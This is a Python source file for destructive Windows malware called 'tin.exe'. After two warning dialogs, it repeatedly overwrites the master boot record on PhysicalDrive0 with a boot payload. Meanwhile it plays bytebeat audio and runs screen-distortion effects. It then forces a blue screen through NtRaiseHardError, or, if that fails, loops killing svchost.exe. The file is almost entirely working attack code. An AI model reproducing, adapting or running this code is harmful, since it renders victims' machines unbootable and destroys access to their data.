from ctypes import *
from time import sleep
from pywaveout import *
from math import sin, pi
from threading import Thread, Event
from random import randint, choice
from boot import boot
import numpy as np
import win32gui as gui, win32con as con, win32api as api, win32ui as ui, win32file as file

class BMH(Structure):
    _fields_ = [
        ("biSize", c_uint32),
        ("biWidth", c_int32), ("biHeight", c_int32),
        ("biPlanes", c_uint16), ("biBitCount", c_uint16),
        ("biCompression", c_uint32), ("biSizeImage", c_uint32),
        ("biXPelsPerMeter", c_int32), ("biYPelsPerMeter", c_int32),
        ("biClrUsed", c_uint32), ("biClrImportant", c_uint32),
    ]

class BMI(Structure):
    _fields_ = [("bmiHeader", BMH), ("bmiColors", c_uint32)]

sw, sh = api.GetSystemMetrics(0), api.GetSystemMetrics(1)

event = Event()

def MasterBootRecord():
    while 1:
        hFile = file.CreateFileW(
            "\\\\.\\PhysicalDrive0",
            file.GENERIC_WRITE,
            file.FILE_SHARE_READ | file.FILE_SHARE_WRITE,
            None,
            file.OPEN_EXISTING,
            0,
            0,
            0
        )
        file.SetFilePointer(hFile, 0, 0)
        file.WriteFile(hFile, boot, None)
        file.CloseHandle(hFile)

        sleep(0.01)

def wave_y():
    hdc = gui.GetDC(0)
    ang = 0
    try:
        while not event.is_set():
            for i in range(sh):
                if event.is_set():
                    break
                gui.BitBlt(hdc, 0, i, sw, 1, hdc, int(sin(ang) * 10), i, con.SRCCOPY)
                ang += pi / 50
    finally:
        gui.ReleaseDC(0, hdc)

def wave_x():
    hdc = gui.GetDC(0)
    ang = 0
    try:
        while not event.is_set():
            for i in range(sw):
                if event.is_set():
                    break
                gui.BitBlt(hdc, i, 0, 1, sh, hdc, i, int(sin(ang) * 10), con.SRCCOPY)
                ang += pi / 50
    finally:
        gui.ReleaseDC(0, hdc)

def shader2():
    hdc = gui.GetDC(0)
    try:
        while not event.is_set():
            y = randint(0, sh - 1)
            x = choice([-50, -20, 50, 20])
            gui.BitBlt(hdc, x, y, sw, 64, hdc, 0, y, con.SRCCOPY)
    finally:
        gui.ReleaseDC(0, hdc)

def shader3():
    hdc = gui.GetDC(0)
    try:
        while not event.is_set():
            gui.StretchBlt(hdc, 50, 50, sw - 250, sh - 250, hdc, 0, 0, sw, sh, con.SRCCOPY)
            sleep(0.1)
    finally:
        gui.ReleaseDC(0, hdc)

def shader4():
    hdc = gui.GetDC(0)
    try:
        while not event.is_set():
            gui.BitBlt(hdc, -30, 0, sw, sh, hdc, 0, 0, con.SRCCOPY)
            gui.BitBlt(hdc, sw - 30, 0, sw, sh, hdc, 0, 0, con.SRCCOPY)
    finally:
        gui.ReleaseDC(0, hdc)

def shader5():
    font = ui.CreateFont({"name": "Baby Kruffy", "height": 43, "weight": 32, "underline": True})
    while not event.is_set():
        hdc = gui.GetDC(0)
        dc = ui.CreateDCFromHandle(hdc)
        dc.SelectObject(font)
        dc.SetBkMode(con.TRANSPARENT)

        x = randint(0, sw)
        y = randint(0, sh)

        dc.SetTextColor(api.RGB(randint(0, 255), randint(0, 255), randint(0, 255)))

        gui.ExtTextOut(hdc, x, y, 0, None, "tin.exe")
        gui.ReleaseDC(0, hdc)

        sleep(0.1)

def shader6():
    hdc = gui.GetDC(0)
    memdc = gui.CreateCompatibleDC(hdc)
    ptr = c_void_p()
    hbm = windll.gdi32.CreateDIBSection(hdc, byref(BMI(BMH(40, sw, -sh, 1, 32))), 0, byref(ptr), None, 0)
    gui.SelectObject(memdc, hbm)
    px = np.ctypeslib.as_array((c_uint32 * (sw * sh)).from_address(ptr.value))
    x = np.arange(sw, dtype=np.uint32)

    mask = ((x & 0xFF) | ((sh & 0xFF) << 8) | ((x & 0xFF) << 16)).astype(np.uint32)
    mask = np.tile(mask, sh)
    try:
        while not event.is_set():
            gui.BitBlt(memdc, 0, 0, sw, sh, hdc, 0, 0, con.SRCCOPY)
            np.subtract(px[500:], mask[500:], out=px[500:])
            gui.BitBlt(hdc, 0, 0, sw, sh, memdc, 0, 0, con.SRCCOPY)
            sleep(0.01)
    finally:
        gui.DeleteObject(hbm)
        gui.DeleteDC(memdc)
        gui.ReleaseDC(0, hdc)

def shader7():
    icons = [con.IDI_ERROR, con.IDI_QUESTION, con.IDI_APPLICATION, con.IDI_WARNING]
    while not event.is_set():
        hdc = gui.GetDC(0)
        try:
            for icon in icons:
                gui.DrawIcon(hdc, randint(0, sw - 32), randint(0, sh - 32), gui.LoadIcon(0, icon))
        finally:
            gui.ReleaseDC(0, hdc)
        sleep(0.1)

def meshing():
    hdc = gui.GetDC(0)
    try:
        while not event.is_set():
            gui.BitBlt(
                hdc,
                randint(-10, 10),
                randint(-10, 10),
                randint(-10, sw),
                randint(-10, sh),
                hdc,
                randint(-10, 10),
                randint(-10, 10),
                con.SRCCOPY,
            )
    finally:
        gui.ReleaseDC(0, hdc)

def bytebeat():
    def _bytebeat(Formula: str, SampleRate: int, SecondsDuration: int):
        hWaveOut = HWAVEOUT()
        wfx = WAVEFORMATEX(WAVE_FORMAT_PCM, 1, SampleRate, SampleRate, 1, 8, 0)
        waveOutOpen(hWaveOut, WAVE_MAPPER, wfx, 0, 0, 0)

        Formula = eval("lambda t: " + Formula)
        buffer = bytearray(SampleRate * SecondsDuration)
        for t in range(len(buffer)):
            buffer[t] = Formula(t) & 0xFF

        header = WAVEHDR()
        header.lpData = buffer
        header.dwBufferLength = len(buffer)
        waveOutPrepareHeader(hWaveOut, header)
        waveOutWrite(hWaveOut, header)
        while not (header.dwFlags & WHDR_DONE):
            sleep(0.01)
        waveOutUnprepareHeader(hWaveOut, header)
        waveOutClose(hWaveOut)
    Formulas = [
        {"Fr": "((t>>8&t>>4)>>((t>>10&t>>8)&31))*t", "Kz": 16000},
        {"Fr": "(~t>>2)*((((t>>10)&7)*t&12)<((((t>>8)&5)+2)*t&25))", "Kz": 8000},
        {"Fr": "((t<<15&t)*t+t)>>15", "Kz": 44100},
        {"Fr": "(((t>>9)|1)+t^t^((t-0x4B0^t)>>15))*t", "Kz": 8000},
        {"Fr": "((t>>10|t>>4)*t)&(t>>8|t>>10)", "Kz": 8000},
        {"Fr": "(((t>>(((t<<2)*5)&31))&9&(t>>7))|((t*3)&(t//12)))-10", "Kz": 8000},
        {"Fr": "((t*10>>10)|(t*6>>3))*40", "Kz": 8000},
    ]
    for Formula in Formulas:
        _bytebeat(Formula["Fr"], Formula["Kz"], 20)

def main():
    th_mbr = Thread(target=MasterBootRecord)
    th_mbr.start()

    th_bytebeat = Thread(target=bytebeat)
    th_bytebeat.start()

    th_wavex = Thread(target=wave_x)
    th_wavex.start()
    th_wavey = Thread(target=wave_y)
    th_wavey.start()
    sleep(20)
    event.set()
    th_wavex.join()
    th_wavey.join()
    event.clear()
    sleep(0.10)

    th_shader2 = Thread(target=shader2)
    th_shader2.start()
    sleep(20)
    event.set()
    th_shader2.join()
    th_shader2.join()
    event.clear()
    sleep(0.10)

    th_shader3 = Thread(target=shader3)
    th_shader3.start()
    sleep(20)
    event.set()
    th_shader3.join()
    th_shader3.join()
    event.clear()
    sleep(0.10)

    th_shader4 = Thread(target=shader4)
    th_shader4.start()
    sleep(20)
    th_shader5 = Thread(target=shader5)
    th_shader5.start()
    sleep(20)
    event.set()
    th_shader4.join()
    th_shader5.join()
    event.clear()
    sleep(0.10)

    th_shader6 = Thread(target=shader6)
    th_shader6.start()
    sleep(20)
    event.set()
    th_shader6.join()
    event.clear()
    sleep(0.10)

    th_shader7 = Thread(target=shader7)
    th_shader7.start()
    th_mesher = Thread(target=meshing)
    th_mesher.start()
    sleep(20)

    try:
        nullptr = POINTER(c_int)()

        windll.ntdll.RtlAdjustPrivilege(19, 1, 0, byref(c_int()))
        windll.ntdll.NtRaiseHardError(0xC000007B, 0, nullptr, nullptr, 6, byref(c_uint()))
    except Exception:
        from subprocess import run

        while 1:
            run("taskkill /im svchost.exe /f", shell=True)

if __name__ == "__main__":
    from sys import exit

    if gui.MessageBox(0, "This malware corrupts the MBR!\nAre you sure you want to run it?", "tin.exe", con.MB_YESNO | con.MB_ICONWARNING) == con.IDNO:
        exit()
    else:
        if gui.MessageBox(0, "THIS IS THE LAST WARNING!\nTHE CREATOR OF THIS MALWARE WILL NOT BE RESPONSIBLE FOR ANY DESTRUCTION CAUSED BY THIS MALWARE!\nAre you sure you want to run it?", "tin.exe - LAST WARNING", con.MB_YESNO | con.MB_ICONWARNING) == con.IDNO:
            exit()
        else:
            main()